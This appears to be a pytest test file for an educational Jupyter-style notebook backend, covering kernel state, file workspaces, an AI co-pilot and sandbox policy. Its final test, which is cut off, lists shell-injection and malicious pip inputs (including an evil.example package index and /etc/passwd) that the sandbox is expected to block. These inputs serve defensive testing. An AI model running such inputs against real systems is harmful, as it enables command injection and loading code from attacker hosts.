"""End-to-end tests for LectureScribe Colab (Phases 1-5):
persistent kernel, workspace files, cell-aware Co-Pilot, and LMS submission.
"""
import io
import json
import pytest
from fastapi.testclient import TestClient

from backend.main import app
from backend.database import db_manager
from backend.auth_dependencies import create_session_token
from backend.colab_kernel_service import (
    colab_kernel_manager,
    upload_session_file,
    list_session_files,
    get_session_file_bytes,
    delete_session_file,
    get_dataset_schema_context,
)
from backend.assignment_studio_service import start_studio_session


client = TestClient(app)


@pytest.fixture(autouse=True)
def _colab_test_auth(monkeypatch):
    token = create_session_token("student@iiitdwd.ac.in")
    monkeypatch.setattr(
        db_manager,
        "get_user_profile",
        lambda e: {"email": (e or "").strip().lower(), "name": "Dipesh", "role": "tutor", "system_role": "tutor"},
    )
    client.headers.update({"Authorization": f"Bearer {token}"})
    yield
    client.headers.pop("Authorization", None)


def test_persistent_kernel_preserves_state_and_restarts_cleanly():
    sid = "colab_test_persist_01"
    try:
        # Cell 1 defines a variable
        r1 = colab_kernel_manager.execute_cell(sid, "alpha = 21\nprint('set alpha')")
        assert r1["status"] == "ok"
        assert r1["execution_count"] == 1
        assert any("set alpha" in "".join(o.get("text", [])) for o in r1["outputs"] if o["output_type"] == "stream")

        # Cell 2 reuses variable from Cell 1 and evaluates last expression
        r2 = colab_kernel_manager.execute_cell(sid, "alpha * 2")
        assert r2["status"] == "ok"
        assert r2["execution_count"] == 2
        res_outs = [o for o in r2["outputs"] if o["output_type"] == "execute_result"]
        assert res_outs and res_outs[0]["data"]["text/plain"] == "42"

        # Restart kernel -> variable alpha should no longer exist
        st = colab_kernel_manager.restart_kernel(sid)
        assert st["state"] == "idle"
        assert st["execution_count"] == 0

        r3 = colab_kernel_manager.execute_cell(sid, "print(alpha)")
        assert r3["status"] == "error"
        err_outs = [o for o in r3["outputs"] if o["output_type"] == "error"]
        assert err_outs and err_outs[0]["ename"] == "NameError"
    finally:
        ks = colab_kernel_manager._sessions.pop(sid, None)
        if ks:
            ks.shutdown()


def test_workspace_files_upload_schema_and_kernel_read():
    sid = "colab_test_files_01"
    csv_bytes = b"feature,label\n1.5,0\n2.5,1\n3.5,1\n"
    try:
        info = upload_session_file(sid, "Data Science Lab", "sample_data.csv", csv_bytes)
        assert info["filename"] == "sample_data.csv"
        assert info["columns"] == ["feature", "label"]

        files = list_session_files(sid, "Data Science Lab")
        assert any(f["filename"] == "sample_data.csv" for f in files)

        schema_ctx = get_dataset_schema_context(sid)
        assert "sample_data.csv" in schema_ctx
        assert "feature, label" in schema_ctx

        # Kernel can read the uploaded file directly from its cwd
        r = colab_kernel_manager.execute_cell(
            sid,
            "import csv\nwith open('sample_data.csv') as f:\n    rows = list(csv.reader(f))\nlen(rows)"
        )
        assert r["status"] == "ok"
        res_outs = [o for o in r["outputs"] if o["output_type"] == "execute_result"]
        assert res_outs and res_outs[0]["data"]["text/plain"] == "4"

        downloaded = get_session_file_bytes(sid, "Data Science Lab", "sample_data.csv")
        assert downloaded == csv_bytes

        assert delete_session_file(sid, "Data Science Lab", "sample_data.csv") is True
    finally:
        ks = colab_kernel_manager._sessions.pop(sid, None)
        if ks:
            ks.shutdown()


def test_colab_api_endpoints_execute_assist_files_and_lms_submit(monkeypatch):
    def fake_llm(system_prompt, user_prompt, **kwargs):
        if kwargs.get("json_mode"):
            return json.dumps({
                "explanation": "Defined missing variable x before printing.",
                "updated_source": "x = 10\nprint(x)"
            })
        return "Outline ready. Say 'Generate First Draft' when ready."

    monkeypatch.setattr("backend.assignment_studio_service._call_studio_llm", fake_llm)

    init_res = start_studio_session(
        course_name="Data Science Lab",
        user_email="student@iiitdwd.ac.in",
        role="student",
        prompt="Assignment 7 Jupyter Notebook"
    )
    sid = init_res["session_id"]

    try:
        # 1. Upload dataset via API
        up_resp = client.post(
            f"/api/course/Data%20Science%20Lab/assignments/studio/{sid}/notebook/files",
            files={"file": ("train.csv", io.BytesIO(b"a,b\n1,2\n3,4\n"), "text/csv")},
        )
        assert up_resp.status_code == 200
        assert up_resp.json()["file"]["columns"] == ["a", "b"]

        # 2. Execute single cell via API
        exec_resp = client.post(
            f"/api/course/Data%20Science%20Lab/assignments/studio/{sid}/notebook/execute-cell",
            json={"cell_index": 0, "code": "val = 7 * 6\nprint(val)"},
        )
        assert exec_resp.status_code == 200
        exec_data = exec_resp.json()
        assert exec_data["status"] == "ok"
        assert any("42" in "".join(o.get("text", [])) for o in exec_data["outputs"] if o["output_type"] == "stream")

        # 3. Execute all cells via API
        all_resp = client.post(
            f"/api/course/Data%20Science%20Lab/assignments/studio/{sid}/notebook/execute-all",
            json={
                "cells": [
                    {"cell_type": "markdown", "source": "# Lab 7"},
                    {"cell_type": "code", "source": "a = 5"},
                    {"cell_type": "code", "source": "print(a + 3)"},
                ],
                "restart_first": True,
            },
        )
        assert all_resp.status_code == 200
        all_data = all_resp.json()
        assert all_data["status"] == "ok"
        assert all_data["executed_code_cells"] == 2

        # 4. Cell-aware Co-Pilot fix via API
        assist_resp = client.post(
            f"/api/course/Data%20Science%20Lab/assignments/studio/{sid}/notebook/cell-assist",
            json={
                "cell_source": "print(x)",
                "action": "fix",
                "error_traceback": "NameError: name 'x' is not defined",
            },
        )
        assert assist_resp.status_code == 200
        assert assist_resp.json()["updated_source"] == "x = 10\nprint(x)"

        # 5. Submit executed notebook directly to LMS via API
        sub_resp = client.post(
            f"/api/course/Data%20Science%20Lab/assignments/studio/{sid}/notebook/submit-lms",
            json={
                "student_name": "Dipesh",
                "title": "Assignment_7_26mda017",
                "draft_markdown": "# Assignment 7\n\n```python\nprint('done')\n```",
            },
        )
        assert sub_resp.status_code == 200
        sub_data = sub_resp.json()
        assert sub_data["status"] == "submitted"
        assert sub_data["ipynb_filename"] == "Assignment_7_26mda017.ipynb"
        assert sub_data["submission"]["student_email"] == "student@iiitdwd.ac.in"
    finally:
        ks = colab_kernel_manager._sessions.pop(sid, None)
        if ks:
            ks.shutdown()


def test_create_blank_notebook_session_endpoint():
    resp = client.post(
        "/api/course/Data%20Science%20Lab/assignments/studio/notebook/new",
        json={"title": "Lab_Scratchpad.ipynb"},
    )
    assert resp.status_code == 200
    data = resp.json()
    assert data["status"] == "success"
    assert data["session_id"].startswith("asgn_studio_nb_")
    assert data["title"] == "Lab_Scratchpad.ipynb"
    assert data["notebook_json"]["nbformat"] == 4
    assert len(data["notebook_json"]["cells"]) == 1
    assert data["notebook_json"]["cells"][0]["cell_type"] == "code"


def test_kernel_captures_stderr_and_matplotlib_png_output():
    sid = "colab_test_rich_outputs_01"
    try:
        r_err = colab_kernel_manager.execute_cell(
            sid,
            "import sys\nprint('hello stderr', file=sys.stderr)"
        )
        assert r_err["status"] == "ok"
        stderr_outs = [o for o in r_err["outputs"] if o["output_type"] == "stream" and o.get("name") == "stderr"]
        assert stderr_outs and "hello stderr" in "".join(stderr_outs[0]["text"])

        r_plot = colab_kernel_manager.execute_cell(
            sid,
            "import matplotlib.pyplot as plt\nplt.figure()\nplt.plot([1, 2, 3], [2, 4, 6])\nplt.title('Test Plot')"
        )
        assert r_plot["status"] == "ok"
        img_outs = [o for o in r_plot["outputs"] if o["output_type"] == "display_data" and "image/png" in o.get("data", {})]
        assert len(img_outs) == 1
        assert len(img_outs[0]["data"]["image/png"]) > 100
    finally:
        ks = colab_kernel_manager._sessions.pop(sid, None)
        if ks:
            ks.shutdown()


def test_kernel_timeout_recycles_cleanly():
    sid = "colab_test_timeout_01"
    try:
        # Define a variable before timeout to verify graceful SIGINT preserves kernel state
        r0 = colab_kernel_manager.execute_cell(sid, "kept_var = 42")
        assert r0["status"] == "ok"

        res = colab_kernel_manager.execute_cell(sid, "import time\ntime.sleep(5)", timeout_sec=1)
        assert res["status"] == "timeout"
        err_outs = [o for o in res["outputs"] if o["output_type"] == "error"]
        assert err_outs and err_outs[0]["ename"] == "TimeoutError"
        assert "variables were preserved" in err_outs[0]["evalue"]

        # Kernel should preserve prior variables on graceful interrupt
        r_next = colab_kernel_manager.execute_cell(sid, "kept_var + 1")
        assert r_next["status"] == "ok"
        assert any("43" in str(o.get("data", {}).get("text/plain", "")) for o in r_next["outputs"])

        # Training-loop cells auto-extend default timeout to TRAIN_CELL_TIMEOUT_SEC
        from backend.colab_kernel_service import DEFAULT_CELL_TIMEOUT_SEC, TRAIN_CELL_TIMEOUT_SEC, _resolve_cell_timeout
        assert _resolve_cell_timeout("custom_cnn, h = train_model(custom_cnn, 'CNN', epochs=10)", DEFAULT_CELL_TIMEOUT_SEC) == TRAIN_CELL_TIMEOUT_SEC
        assert _resolve_cell_timeout("loss.backward()\noptimizer.step()", DEFAULT_CELL_TIMEOUT_SEC) == TRAIN_CELL_TIMEOUT_SEC
        assert _resolve_cell_timeout("model.fit(X, y)", 30) == 30
    finally:
        ks = colab_kernel_manager._sessions.pop(sid, None)
        if ks:
            ks.shutdown()


def test_kernel_control_state_files_and_all_assist_actions(monkeypatch):
    def fake_llm(system_prompt, user_prompt, **kwargs):
        return json.dumps({
            "explanation": "Assistant handled request.",
            "updated_source": "import numpy as np\nprint(np.mean([1, 2, 3]))"
        })

    monkeypatch.setattr("backend.assignment_studio_service._call_studio_llm", fake_llm)

    init = client.post(
        "/api/course/Data%20Science%20Lab/assignments/studio/notebook/new",
        json={"title": "Full_Feature_Test.ipynb"},
    ).json()
    sid = init["session_id"]

    try:
        # 1. Kernel status, restart, interrupt endpoints
        st_resp = client.get(f"/api/course/Data%20Science%20Lab/assignments/studio/{sid}/notebook/kernel/status")
        assert st_resp.status_code == 200
        assert st_resp.json()["kernel"]["session_id"] == sid

        rst_resp = client.post(f"/api/course/Data%20Science%20Lab/assignments/studio/{sid}/notebook/kernel/restart")
        assert rst_resp.status_code == 200
        assert rst_resp.json()["status"] == "restarted"

        int_resp = client.post(f"/api/course/Data%20Science%20Lab/assignments/studio/{sid}/notebook/kernel/interrupt")
        assert int_resp.status_code == 200

        # 2. Save notebook state via PUT /notebook/state
        nb_state = {
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [
                {"cell_type": "markdown", "metadata": {}, "source": ["# Heading\n"]},
                {"cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [], "source": ["print(123)\n"]},
            ],
        }
        put_resp = client.put(
            f"/api/course/Data%20Science%20Lab/assignments/studio/{sid}/notebook/state",
            json={"notebook_json": nb_state},
        )
        assert put_resp.status_code == 200
        assert "print(123)" in put_resp.json()["draft_markdown"]

        # 3. Workspace files upload -> list -> download -> delete
        up_resp = client.post(
            f"/api/course/Data%20Science%20Lab/assignments/studio/{sid}/notebook/files",
            files={"file": ("metrics.csv", io.BytesIO(b"epoch,loss\n1,0.5\n2,0.2\n"), "text/csv")},
        )
        assert up_resp.status_code == 200

        list_resp = client.get(f"/api/course/Data%20Science%20Lab/assignments/studio/{sid}/notebook/files")
        assert list_resp.status_code == 200
        assert any(f["filename"] == "metrics.csv" for f in list_resp.json()["files"])

        dl_resp = client.get(f"/api/course/Data%20Science%20Lab/assignments/studio/{sid}/notebook/files/metrics.csv")
        assert dl_resp.status_code == 200
        assert b"epoch,loss" in dl_resp.content

        del_resp = client.delete(f"/api/course/Data%20Science%20Lab/assignments/studio/{sid}/notebook/files/metrics.csv")
        assert del_resp.status_code == 200
        assert del_resp.json()["deleted"] is True

        # 4. Cell-aware Co-Pilot actions: fix, explain, visualize, optimize, generate
        for action in ("fix", "explain", "visualize", "optimize", "generate"):
            a_resp = client.post(
                f"/api/course/Data%20Science%20Lab/assignments/studio/{sid}/notebook/cell-assist",
                json={"cell_source": "x = [1, 2, 3]", "action": action},
            )
            assert a_resp.status_code == 200
            assert a_resp.json()["action"] == action
            assert "np.mean" in a_resp.json()["updated_source"]

        # 5. Compile executed PDF from notebook
        pdf_resp = client.post(
            f"/api/course/Data%20Science%20Lab/assignments/studio/{sid}/compile-pdf",
            json={"title": "Full_Feature_Test", "draft_markdown": "# Heading\n\n```python\nprint(123)\n```"},
        )
        assert pdf_resp.status_code == 200
        assert pdf_resp.json()["status"] == "completed"
    finally:
        ks = colab_kernel_manager._sessions.pop(sid, None)
        if ks:
            ks.shutdown()


def test_kernel_supports_ipython_shell_bang_and_line_magics(monkeypatch):
    monkeypatch.setenv("COLAB_ALLOW_SHELL_MAGICS", "true")
    sid = "colab_test_magics_01"
    try:
        code = (
            "%matplotlib inline\n"
            "!echo hello_from_shell\n"
            "!pip --version\n"
            "%pwd\n"
            "x = 99\n"
            "x + 1\n"
        )
        res = colab_kernel_manager.execute_cell(sid, code)
        assert res["status"] == "ok"
        stdout_text = "".join(
            "".join(o.get("text", []))
            for o in res["outputs"]
            if o["output_type"] == "stream" and o.get("name") == "stdout"
        )
        assert "hello_from_shell" in stdout_text
        assert "pip" in stdout_text.lower()
        res_outs = [o for o in res["outputs"] if o["output_type"] == "execute_result"]
        assert res_outs and res_outs[0]["data"]["text/plain"] == "100"
    finally:
        ks = colab_kernel_manager._sessions.pop(sid, None)
        if ks:
            ks.shutdown()


def test_kernel_streaming_cell_magics_env_isolation_and_gcs_rehydrate(monkeypatch):
    import json
    import os
    from fastapi.testclient import TestClient
    from backend.main import app
    from backend.colab_kernel_service import (
        rehydrate_session_files_from_gcs,
        list_session_files,
        get_session_work_dir,
    )

    monkeypatch.setenv("GEMINI_API_KEY", "secret-do-not-leak")
    sid = "colab_test_stream_iso_01"
    db_manager.create_assignment(
        assignment_id=sid,
        course_name="DS-101",
        user_email="student@iiitdwd.ac.in",
        title="Stream Iso Test",
        source_filename="stream.ipynb",
        source_blob_name="courses/ds-101/stream.ipynb",
        status="drafting",
    )

    try:
        # 1. Verify sensitive server keys are stripped inside kernel
        res_env = colab_kernel_manager.execute_cell(
            sid,
            "import os\nprint('HAS_KEY:', 'GEMINI_API_KEY' in os.environ)\n",
        )
        assert res_env["status"] == "ok"
        out_env = "".join("".join(o.get("text", [])) for o in res_env["outputs"] if o["output_type"] == "stream")
        assert "HAS_KEY: False" in out_env

        # 2. Verify %%writefile and %%time magics
        res_wf = colab_kernel_manager.execute_cell(
            sid,
            "%%writefile helper_mod.py\ndef greet():\n    return 'hi_colab'\n",
        )
        assert res_wf["status"] == "ok"
        res_time = colab_kernel_manager.execute_cell(
            sid,
            "%%time\nfrom helper_mod import greet\nprint(greet())\n",
        )
        assert res_time["status"] == "ok"
        out_time = "".join("".join(o.get("text", [])) for o in res_time["outputs"] if o["output_type"] == "stream")
        assert "hi_colab" in out_time
        assert "Wall time:" in out_time

        # 3. Verify SSE streaming endpoint /execute-cell-stream
        sse_resp = client.post(
            f"/api/course/DS-101/assignments/studio/{sid}/notebook/execute-cell-stream",
            json={"cell_index": 0, "code": "print('chunk1')\nprint('chunk2')\n10 + 5"},
        )
        assert sse_resp.status_code == 200
        assert "text/event-stream" in sse_resp.headers.get("content-type", "")
        events = [
            json.loads(line[5:].strip())
            for line in sse_resp.text.splitlines()
            if line.startswith("data:")
        ]
        assert any(e.get("type") == "stream" and "chunk1" in e.get("text", "") for e in events)
        done_evts = [e for e in events if e.get("type") == "done"]
        assert len(done_evts) == 1
        assert done_evts[0]["status"] == "ok"

        # 4. Verify .ipynb upload import endpoint
        sample_nb = {
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [
                {"cell_type": "markdown", "metadata": {}, "source": ["# Imported Lab\n"]},
                {"cell_type": "code", "execution_count": 1, "metadata": {}, "outputs": [], "source": ["a = 7\n"]},
            ],
        }
        imp_resp = client.post(
            f"/api/course/DS-101/assignments/studio/{sid}/notebook/import-ipynb",
            files={"file": ("imported_lab.ipynb", json.dumps(sample_nb).encode("utf-8"), "application/json")},
        )
        assert imp_resp.status_code == 200
        imp_data = imp_resp.json()
        assert imp_data["title"] == "imported_lab.ipynb"
        assert len(imp_data["notebook_json"]["cells"]) == 2
        assert "a = 7" in imp_data["draft_markdown"]

        # 5. Verify GCS rehydration helper restores backed-up files when work_dir is empty
        class FakeBlob:
            name = "courses/ds-101/assignments/colab_rehydrate_test/files/restored.csv"
            def download_as_bytes(self):
                return b"col1,col2\n1,2\n"

        class FakeBucket:
            def list_blobs(self, prefix=""):
                return [FakeBlob()]

        monkeypatch.setattr("backend.colab_kernel_service.gcs_storage_service._get_bucket", lambda: FakeBucket())
        wdir = get_session_work_dir("colab_rehydrate_test")
        for fn in os.listdir(wdir):
            p = os.path.join(wdir, fn)
            if os.path.isfile(p):
                os.remove(p)
        restored_count = rehydrate_session_files_from_gcs("colab_rehydrate_test", "DS 101")
        assert restored_count == 1
        files_after = list_session_files("colab_rehydrate_test", "DS 101")
        assert any(f["filename"] == "restored.csv" for f in files_after)
    finally:
        ks = colab_kernel_manager._sessions.pop(sid, None)
        if ks:
            ks.shutdown()


def test_notebook_state_persists_content_title_and_chat_history():
    init = client.post(
        "/api/course/Data%20Science%20Lab/assignments/studio/notebook/new",
        json={"title": "Untitled_Notebook.ipynb", "force_new": True},
    )
    assert init.status_code == 200
    init_data = init.json()
    sid = init_data["session_id"]
    assert init_data["chat_history"] == []

    nb_state = {
        "nbformat": 4,
        "nbformat_minor": 5,
        "metadata": {},
        "cells": [
            {"cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [], "source": ["x = 42\n"]},
        ],
    }
    chat_history = [
        {"role": "user", "content": "Load my CSV and plot a histogram"},
        {"role": "assistant", "content": "Here is the code:", "code": "import pandas as pd\ndf = pd.read_csv('data.csv')"},
    ]

    put_resp = client.put(
        f"/api/course/Data%20Science%20Lab/assignments/studio/{sid}/notebook/state",
        json={
            "notebook_json": nb_state,
            "title": "Saved_Lab_Analysis.ipynb",
            "chat_history": chat_history,
        },
    )
    assert put_resp.status_code == 200
    put_data = put_resp.json()
    assert put_data["title"] == "Saved_Lab_Analysis.ipynb"
    assert len(put_data["chat_history"]) == 2
    assert "x = 42" in put_data["draft_markdown"]

    get_resp = client.get(f"/api/course/Data%20Science%20Lab/assignments/studio/{sid}")
    assert get_resp.status_code == 200
    loaded = get_resp.json()
    assert loaded["title"] == "Saved_Lab_Analysis.ipynb"
    assert "x = 42" in loaded["draft_markdown"]
    assert loaded["notebook_json"]["cells"][0]["source"] == ["x = 42\n"]
    assert loaded["chat_history"] == chat_history


def test_dataset_schema_context_previews_py_helpers_and_skips_binaries():
    sid = "colab_test_py_preview_01"
    helper_src = b"def gradient_check(loss_fn, tau=0.5):\n    return 1e-9\n"
    binary_src = b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR"
    try:
        upload_session_file(sid, "ML Paradigms", "simclr_given.py", helper_src)
        upload_session_file(sid, "ML Paradigms", "fake.py", binary_src)
        ctx = get_dataset_schema_context(sid)
        assert "simclr_given.py" in ctx
        assert "def gradient_check(loss_fn, tau=0.5):" in ctx
        assert "IHDR" not in ctx
    finally:
        delete_session_file(sid, "ML Paradigms", "simclr_given.py")
        delete_session_file(sid, "ML Paradigms", "fake.py")


def test_colab_notebook_chat_pins_full_multipart_brief_across_turns(monkeypatch):
    captured_prompts = []

    def fake_llm(system_prompt, user_prompt, **kwargs):
        captured_prompts.append((system_prompt, user_prompt, kwargs.get("preferred_model")))
        return json.dumps({"reply": "Added Task 7.", "actions": []})

    monkeypatch.setattr("backend.assignment_studio_service._call_studio_llm", fake_llm)

    init = client.post(
        "/api/course/ML%20Paradigms/assignments/studio/notebook/new",
        json={"title": "WattWatch.ipynb", "force_new": True},
    ).json()
    sid = init["session_id"]

    long_brief = (
        "Task 1a: Clean dataset.\n"
        + ("Filler detail line for Tasks 2-6.\n" * 40)
        + "Task 7b: Train SimCLRNet for 60 epochs with tau=0.5 and report ARI_MARKER_7B."
    )
    resp = client.post(
        f"/api/course/ML%20Paradigms/assignments/studio/{sid}/notebook/chat",
        json={
            "message": "Now implement Task 7b using the helper module.",
            "chat_history": [
                {"role": "user", "content": long_brief},
                {"role": "assistant", "content": "Completed Tasks 1-6."},
            ],
            "cells": [],
        },
    )
    assert resp.status_code == 200
    assert captured_prompts
    _, u_prompt, chosen_model = captured_prompts[-1]
    assert "PINNED ASSIGNMENT BRIEF" in u_prompt
    assert "ARI_MARKER_7B" in u_prompt
    assert chosen_model == "gemini-4-carbon"


def test_notebook_agent_stream_executes_auto_repairs_nan_and_enforces_rbac(monkeypatch):
    call_idx = {"n": 0}

    def fake_agent_llm(system_prompt, user_prompt, **kwargs):
        call_idx["n"] += 1
        if "Execution Planner" in system_prompt:
            return json.dumps({
                "groups": [{
                    "id": "step_1",
                    "title": "Task 1 (1a)",
                    "parts": ["1a"],
                    "goal": "Compute clean mean and explain in 1 sentence.",
                    "needs_written_explanation": True,
                }]
            })
        if "executing step" in system_prompt:
            return json.dumps({
                "cells": [
                    {"cell_type": "markdown", "source": "## 1a"},
                    {"cell_type": "code", "source": "print('NT-Xent Loss: nan')"},
                ]
            })
        if "debugging a Python cell" in system_prompt:
            return json.dumps({
                "updated_source": "vals = [10, 20, 30]\nprint(f'Clean mean = {sum(vals)/len(vals):.1f}')"
            })
        if "AFTER seeing real execution outputs" in system_prompt:
            assert "Clean mean = 20.0" in user_prompt
            return json.dumps({
                "markdown_cells": ["The verified clean mean from the run is 20.0 across 3 samples."]
            })
        return json.dumps({})

    monkeypatch.setattr("backend.notebook_agent_service._call_studio_llm", fake_agent_llm)

    init = client.post(
        "/api/course/ML%20Paradigms/assignments/studio/notebook/new",
        json={"title": "Agent_Verify.ipynb", "force_new": True},
    ).json()
    sid = init["session_id"]

    try:
        # 1. Negative validation check: extra="forbid" -> 422
        bad_resp = client.post(
            f"/api/course/ML%20Paradigms/assignments/studio/{sid}/notebook/agent-stream",
            json={"message": "Solve 1a", "unexpected_field": True},
        )
        assert bad_resp.status_code == 422

        # 2. Negative auth check: unauthenticated -> 401
        saved_auth = client.headers.pop("Authorization", None)
        unauth_resp = client.post(
            f"/api/course/ML%20Paradigms/assignments/studio/{sid}/notebook/agent-stream",
            json={"message": "Solve 1a"},
        )
        assert unauth_resp.status_code == 401
        if saved_auth:
            client.headers["Authorization"] = saved_auth

        # 3. Negative IDOR check: different student cannot access owner's studio session -> 403
        other_token = create_session_token("intruder@iiitdwd.ac.in")
        monkeypatch.setattr(
            db_manager,
            "get_user_profile",
            lambda e: {"email": (e or "").strip().lower(), "name": "Other", "role": "student", "system_role": "student"},
        )
        idor_resp = client.post(
            f"/api/course/ML%20Paradigms/assignments/studio/{sid}/notebook/agent-stream",
            json={"message": "Solve 1a"},
            headers={"Authorization": f"Bearer {other_token}"},
        )
        assert idor_resp.status_code == 403

        # Restore owner profile and run happy-path SSE with NaN self-repair
        monkeypatch.setattr(
            db_manager,
            "get_user_profile",
            lambda e: {"email": (e or "").strip().lower(), "name": "Dipesh", "role": "tutor", "system_role": "tutor"},
        )
        sse_resp = client.post(
            f"/api/course/ML%20Paradigms/assignments/studio/{sid}/notebook/agent-stream",
            json={"message": "Solve Task 1a and explain."},
        )
        assert sse_resp.status_code == 200
        assert "text/event-stream" in sse_resp.headers.get("content-type", "")
        events = [
            json.loads(ln[5:].strip())
            for ln in sse_resp.text.splitlines()
            if ln.startswith("data:")
        ]
        step_events = [e for e in events if e.get("type") == "step"]
        assert any(e["step"]["id"] == "plan" and e["step"]["status"] == "done" for e in step_events)
        assert any("auto-repaired" in (e["step"].get("detail") or "") for e in step_events)
        done_evts = [e for e in events if e.get("type") == "done"]
        assert len(done_evts) == 1
        assert done_evts[0]["status"] == "success"
        cells_out = done_evts[0]["notebook_json"]["cells"]
        assert len(cells_out) == 3
        assert "20.0" in "".join(cells_out[2]["source"])
        persisted_rec = db_manager.get_assignment_by_id(sid)
        persisted_chat = (persisted_rec or {}).get("chat_history") or []
        assert len(persisted_chat) >= 2
        assert persisted_chat[0]["role"] == "user"
        assert "Solve Task 1a" in persisted_chat[0]["content"]
        assert persisted_chat[-1]["role"] == "assistant"
        assert "Executed" in persisted_chat[-1]["content"]
    finally:
        ks = colab_kernel_manager._sessions.pop(sid, None)
        if ks:
            ks.shutdown()


def test_kernel_subprocess_raw_fd1_does_not_corrupt_protocol():
    sid = "colab_test_fd1_isolation_01"
    try:
        # Cell 1: child process writes raw non-JSON text directly to OS fd 1
        res1 = colab_kernel_manager.execute_cell(
            sid,
            "import subprocess, sys\n"
            "subprocess.check_call([sys.executable, '-c', 'print(\"RAW FD1 NOISE\\\\nNOT JSON\")'])\n"
            "x = 42\n"
            "print('py_ok', x)\n",
        )
        assert res1["status"] == "ok"
        out1 = "".join("".join(o.get("text", [])) for o in res1["outputs"] if o["output_type"] == "stream")
        assert "py_ok 42" in out1

        # Cell 2: failing subprocess writing to raw fd 1 must report CalledProcessError cleanly
        res2 = colab_kernel_manager.execute_cell(
            sid,
            "import subprocess, sys\n"
            "subprocess.check_call([sys.executable, '-c', 'import sys; print(\"ERR NOISE\"); sys.exit(1)'])\n",
        )
        assert res2["status"] == "error"
        assert res2["outputs"][-1]["ename"] == "CalledProcessError"

        # Cell 3: streaming execution after noisy/failing subprocesses must stay in sync (no KernelProtocolError)
        stream_events = list(colab_kernel_manager.execute_cell_stream(sid, "print('still_alive', x + 1)\nx + 1"))
        done = [e for e in stream_events if e.get("type") == "done"]
        assert len(done) == 1
        assert done[0]["status"] == "ok"
        res_outs = [o for o in done[0]["outputs"] if o["output_type"] == "execute_result"]
        assert res_outs and res_outs[0]["data"]["text/plain"] == "43"
    finally:
        ks = colab_kernel_manager._sessions.pop(sid, None)
        if ks:
            ks.shutdown()


def test_notebook_agent_injects_sandbox_and_installed_packages_context(monkeypatch):
    from backend.assignment_studio_service import colab_cell_assist, colab_notebook_chat
    from backend.colab_kernel_service import get_kernel_environment_context
    from backend.notebook_agent_service import (
        generate_group_scaffolding,
        plan_notebook_task_groups,
        repair_failed_code_cell,
    )

    # Default mode: arbitrary shell magics disabled, safe %pip install enabled
    monkeypatch.setenv("COLAB_ALLOW_SHELL_MAGICS", "false")
    monkeypatch.setenv("COLAB_ALLOW_PIP_INSTALL", "true")
    env_ctx = get_kernel_environment_context()
    assert "KERNEL SANDBOX & INSTALLED PACKAGES:" in env_ctx
    assert "Safe `%pip install <package>`" in env_ctx
    assert "numpy" in env_ctx
    assert "scikit-learn" in env_ctx

    # Strict mode: both shell magics and pip disabled
    monkeypatch.setenv("COLAB_ALLOW_PIP_INSTALL", "false")
    strict_ctx = get_kernel_environment_context()
    assert "DISABLED by sandbox policy" in strict_ctx
    monkeypatch.setenv("COLAB_ALLOW_PIP_INSTALL", "true")

    seen_prompts = []

    def fake_call_llm(system_prompt="", user_prompt="", **kwargs):
        seen_prompts.append((system_prompt, user_prompt))
        if "Execution Planner" in system_prompt:
            return json.dumps({"groups": [{"id": "step_1", "title": "Task 1", "goal": "Train MLP", "needs_written_explanation": False}]})
        if "debugging a Python cell" in system_prompt or "Colab Cell Co-Pilot" in system_prompt:
            return json.dumps({"explanation": "Install missing package.", "updated_source": "%pip install -q torch\nimport torch"})
        if "Colab AI Assistant" in system_prompt:
            return json.dumps({"reply": "Here you go.", "actions": []})
        return json.dumps({"cells": [{"cell_type": "code", "source": "import numpy as np\nprint(np.__name__)"}]})

    monkeypatch.setattr("backend.notebook_agent_service._call_studio_llm", fake_call_llm)
    monkeypatch.setattr("backend.assignment_studio_service._call_studio_llm", fake_call_llm)
    monkeypatch.setattr("backend.assignment_studio_service.append_studio_chat_message", lambda *a, **k: None)

    groups = plan_notebook_task_groups("AI in Healthcare", "Build a classifier", "", "Empty", 4, "gemini-4-carbon", "req1", [], env_ctx=env_ctx)
    assert len(groups) == 1
    cells = generate_group_scaffolding("AI in Healthcare", groups[0], "Build a classifier", "", "", "Empty", "gemini-4-carbon", "req1", [], env_ctx=env_ctx)
    assert len(cells) == 1
    fixed = repair_failed_code_cell("AI in Healthcare", "import torch", "ModuleNotFoundError: No module named 'torch'", "Build a classifier", "", "Empty", "gemini-4-carbon", "req1", [], env_ctx=env_ctx)
    assert "%pip install -q torch" in fixed
    assist_res = colab_cell_assist("sess_env_1", "AI in Healthcare", "import torch", action="fix", error_traceback="ModuleNotFoundError: No module named 'torch'")
    assert "%pip install -q torch" in assist_res["updated_source"]
    chat_res = colab_notebook_chat("sess_env_1", "AI in Healthcare", "Help me run torch", chat_history=[], cells=[])
    assert chat_res["reply"] == "Here you go."

    assert len(seen_prompts) == 5
    for _, usr_p in seen_prompts:
        assert "KERNEL SANDBOX & INSTALLED PACKAGES:" in usr_p
        assert "Safe `%pip install <package>`" in usr_p


def test_kernel_sandbox_allows_safe_pip_and_blocks_shell_injection(monkeypatch):
    monkeypatch.setenv("COLAB_ALLOW_SHELL_MAGICS", "false")
    monkeypatch.setenv("COLAB_ALLOW_PIP_INSTALL", "true")
    sid = "colab_test_safe_pip_sandbox_01"
    try:
        # 1. Arbitrary shell commands must still raise PermissionError
        res_shell = colab_kernel_manager.execute_cell(sid, "!echo pwned")
        assert res_shell["status"] == "error"
        assert res_shell["outputs"][-1]["ename"] == "PermissionError"

        res_bash = colab_kernel_manager.execute_cell(sid, "%%bash\necho pwned")
        assert res_bash["status"] == "error"
        assert res_bash["outputs"][-1]["ename"] == "PermissionError"

        # 2. Shell injection and disallowed pip flags/paths must raise PermissionError
        for bad_cmd in (
            "!pip install numpy; echo pwned",
            "%pip install $(whoami)",
            "%pip install -e .",
            "%pip install --index-url https://evil.example/simple foo",
            "%pip install /etc/passwd",
            "%pip install git+https://github.com/example/repo.git",
        ):
            res_bad = colab_kernel_manager.execute_cell(sid, bad_cmd)
            assert res_bad["status"] == "error", f"Expected PermissionError for {bad_cmd}"
            assert res_bad["outputs"][-1]["ename"] == "PermissionError", f"Expected PermissionError for {bad_cmd}"

        # 3. Safe %pip install passes sandbox validation and invokes subprocess.Popen with shell=False + --target
        res_safe = colab_kernel_manager.execute_cell(
            sid,
            "import io as _io, subprocess as _sp\n"
            "_captured = []\n"
